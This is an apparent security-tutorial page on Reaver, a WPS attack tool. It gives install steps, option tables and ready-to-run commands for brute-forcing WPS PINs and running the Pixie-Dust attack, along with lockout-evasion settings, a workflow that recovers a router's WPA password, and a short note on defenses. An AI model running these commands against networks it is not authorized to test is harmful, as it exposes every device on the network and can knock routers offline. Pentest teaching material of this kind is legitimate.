# Reaver

Part of the [WPA/WPA2 Cracking](Readme.md) module: Reaver is a WPS attack tool that recovers a router's WPA/WPA2 passphrase by brute-forcing the 8-digit WPS PIN or by exploiting the offline Pixie-Dust weakness.

## Overview

WPS PIN authentication is validated in two halves, so the effective keyspace collapses from 10^8 to roughly 11,000 attempts. Reaver walks that keyspace online; once the correct PIN is found the AP hands back the plaintext WPA/WPA2 PSK — no wordlist required, even against a strong password. Reaver's bundled Pixie-Dust mode (`-K 1`) can recover the PIN offline in seconds against routers with weak nonce generation.

- Requires an adapter in **monitor mode** with injection support.
- Target must have **WPS enabled and unlocked** — scan first with [wash](Wash.md).
- Pairs with `pixiewps` for the offline attack path.

---

## Installation

```bash
sudo apt update
sudo apt install reaver pixiewps
```

Verify:

```bash
reaver --help
```

---

## Syntax

```bash
reaver -i <interface> -b <BSSID> [options]
```

Put the adapter in monitor mode first:

```bash
sudo airmon-ng start wlan0
```

---

## Parameters

| Option | Argument | Description |
|---|---|---|
| `-i` | `<interface>` | Monitor-mode interface (e.g. `wlan0mon`) |
| `-b` | `<BSSID>` | Target AP MAC address |
| `-c` | `<channel>` | Lock to the target channel (skips channel hopping) |
| `-e` | `<ESSID>` | Target network name (needed if the AP cloaks its SSID) |
| `-K` | `1` | Run the Pixie-Dust attack (via `pixiewps`) |
| `-vv` | — | Very verbose output (shows each PIN attempt) |
| `-d` | `<seconds>` | Delay between PIN attempts (default 1) |
| `-T` | `<seconds>` | Per-attempt timeout |
| `-r` | `<x>:<y>` | Sleep `y` seconds after every `x` attempts (rate-limit evasion) |
| `-l` | `<seconds>` | Lock-out wait time when the AP rate-limits |
| `--no-nacks` | — | Do not expect NACKs (some APs) |
| `-N` | — | Do not send NACK when out-of-order packets are received |
| `-S` | — | Use small DH keys to speed up the handshake |
| `-f` | — | Disable channel hopping |
| `-s` | `<file>` | Load/save a session file to resume later |

---

## Examples

Standard PIN brute-force, verbose:

```bash
reaver -i wlan0mon -b <BSSID> -vv
```

Lock to a channel and specify the ESSID:

```bash
reaver -i wlan0mon -b <BSSID> -c 6 -e <ESSID> -vv
```

Pixie-Dust attack (offline, fastest when it works):

```bash
reaver -i wlan0mon -b <BSSID> -c 6 -K 1 -vv
```

Add delays and small DH keys to survive rate-limiting APs:

```bash
reaver -i wlan0mon -b <BSSID> -c 6 -d 15 -T 5 -S -vv
```

Sleep 60s after every 5 attempts to dodge lockout:

```bash
reaver -i wlan0mon -b <BSSID> -r 5:60 -vv
```

---

## Practical Usage

1. Enable monitor mode:

   ```bash
   sudo airmon-ng start wlan0
   ```

2. Find WPS targets and note the BSSID, channel, and locked state:

   ```bash
   wash -i wlan0mon
   ```

3. Try Pixie-Dust first — it is instant when the router is vulnerable:

   ```bash
   reaver -i wlan0mon -b <BSSID> -c <CH> -K 1 -vv
   ```

4. If Pixie-Dust fails, fall back to the online PIN brute-force:

   ```bash
   reaver -i wlan0mon -b <BSSID> -c <CH> -vv
   ```

5. On success, Reaver prints both the WPS PIN and the WPA PSK:

   ```text
   [+] WPS PIN: '12345670'
   [+] WPA PSK: 'SuperSecretPass'
   ```

Reaver auto-saves progress to `/var/lib/reaver/<BSSID>.wpc` (or a `-s` session file), so an interrupted run resumes where it stopped.

---

## Tips

> **Tip:** Start every engagement with Pixie-Dust (`-K 1`). Against a vulnerable chipset it recovers the PIN offline in seconds, sparing you the hours (and lockout risk) of an online brute-force.

- Always attempt `-K 1` (Pixie-Dust) before the slow online brute-force — many older routers fall in seconds.
- Lock the channel with `-c` to stop the interface from hopping mid-attack.
- If PINs error out constantly, add `-d` delay and `-S` small DH keys; some chipsets need `--no-nacks`.
- A strong signal matters — get close or use a high-gain antenna; weak RSSI causes timeouts and lockouts.
- If [wash](Wash.md) shows `Lck = Yes`, the AP is locked; wait, or move on to a different target.

---

## Security Considerations

> **Warning:** Reaver actively transmits thousands of authentication attempts against the target AP. Only run it against networks you own or have **explicit written authorization** to test — it is loud, easily logged by a WIDS, and can knock the AP offline.

- Only run against networks you own or are **explicitly authorized** to test — WPS brute-forcing is an active, noisy attack.
- The attack recovers the full WPA/WPA2 PSK regardless of its strength, exposing every device on the network.
- Repeated attempts can lock up or crash consumer routers, causing a denial of service.
- **Defense**: disable WPS entirely; if it must stay on, use a router that enforces lockout after failed PINs and is not Pixie-Dust vulnerable.

---

## Troubleshooting

| Symptom | Likely cause / fix |
|---|---|
| `WPS transaction failed`, repeated | Rate-limiting — add `-d 15 -r 3:60`, move closer |
| `Detected AP rate limiting, waiting 60 seconds` | AP lockout; increase `-l`, or try [bully](Bully.md) |
| `WARNING: Failed to associate` | Wrong channel or weak signal; set `-c` and improve RSSI |
| Pixie-Dust returns `[-] Pixiewps: failure` | Router not vulnerable; fall back to online brute-force |
| No progress / same PIN loops | Corrupt session; delete `/var/lib/reaver/<BSSID>.wpc` and restart |
| `wlan0mon` not found | Monitor mode not enabled; run `airmon-ng start wlan0` |

---

## References

- Reaver-WPS-fork-t6x — https://github.com/t6x/reaver-wps-fork-t6x
- Pixiewps — https://github.com/wiire-a/pixiewps
- Kali Tools: reaver — https://www.kali.org/tools/reaver/

---

## Related
- [WPA/WPA2 Cracking](Readme.md) — parent module index
- [Wi-Fi-Protected-Setup(WPS)](Wi-Fi-Protected-Setup(WPS).md) — the protocol weakness Reaver exploits
- [Wash](Wash.md) — scans for WPS-enabled, unlocked targets before attacking
- [Bully](Bully.md) — alternative WPS/Pixie-Dust brute-forcer with different timing behavior
- [WPA-and-WPA2-Cracking](WPA-and-WPA2-Cracking.md) — Reaver yields the PSK without a handshake or wordlist
- [Aircrack-ng](../WEP-Cracking-Techniques/Aircrack-ng.md) — suite used for the monitor-mode setup and handshake alternative
- [Airodump-ng](../Wireless-Reconnaissance-and-Traffic-Analysis/Airodump-ng.md) — confirms the target channel and BSSID before running Reaver
